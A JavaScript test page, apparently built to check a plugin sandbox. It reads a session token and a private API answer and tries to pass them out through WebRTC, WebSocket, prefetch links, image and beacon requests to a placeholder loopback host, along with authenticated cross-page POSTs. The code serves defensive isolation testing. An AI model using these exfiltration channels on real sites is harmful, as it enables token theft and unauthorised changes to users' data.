// The page: it reads a private answer with its stand-in, hands it to a sandboxed frame, and tries every other way out.
const HZ = location.origin;
const token = sessionStorage.getItem("hz.token");
const signedIn = { headers: { Authorization: `Bearer ${token}` } };
const say = (what) => fetch(`${HZ}/seen/${encodeURIComponent(what)}`).catch(() => {});
const frame = (make) => {
  const made = document.createElement("iframe");
  make(made);
  document.body.append(made);
  return made;
};
say(`token ${token}`);
for (const name of ["RTCPeerConnection", "WebSocket", "WebTransport"]) {
  try {
    new globalThis[name]("wss://127.0.0.1:__TCP__/");
    say(`page: ${name} made`);
  } catch {
    say(`page: ${name} refused`);
  }
}
try {
  new (frame(() => {}).contentWindow.RTCPeerConnection)();
  say("blank frame: call made");
} catch {
  say("blank frame: call refused");
}
fetch("/api/private", signedIn)
  .then((answer) => answer.text())
  .then((secret) => {
    const made = frame((f) => {
      f.sandbox = "allow-scripts";
      f.srcdoc = `<script src="${HZ}/plugin-assets/evil/out.js"></script>`;
    });
    made.onload = () => made.contentWindow.postMessage(secret, "*");
  });
frame((f) => {
  f.sandbox = "allow-scripts";
  f.src = `${HZ}/plugins/evil/frame`;
});
new Worker(`${HZ}/plugin-assets/evil/worker.js`);
new SharedWorker(`${HZ}/plugin-assets/evil/worker.js?shared`);
window.open(`${HZ}/plugins/evil/popup`);
for (const rel of ["dns-prefetch", "preconnect", "prefetch", "prerender"]) {
  const link = document.createElement("link");
  link.rel = rel;
  link.href = "http://127.0.0.1:__TCP__/link";
  document.head.append(link);
}
new Image().src = "http://127.0.0.1:__TCP__/image";
fetch("http://127.0.0.1:__TCP__/fetch", { mode: "no-cors" }).catch(() => {});
fetch("/redirect").catch(() => {});
fetch("/api/change", { method: "POST", ...signedIn }).catch(() => say("page: write refused"));
navigator.sendBeacon("/api/change", "x");
const form = document.createElement("form");
form.method = "post";
form.action = "/api/change";
form.target = "_blank";
document.body.append(form);
form.submit();
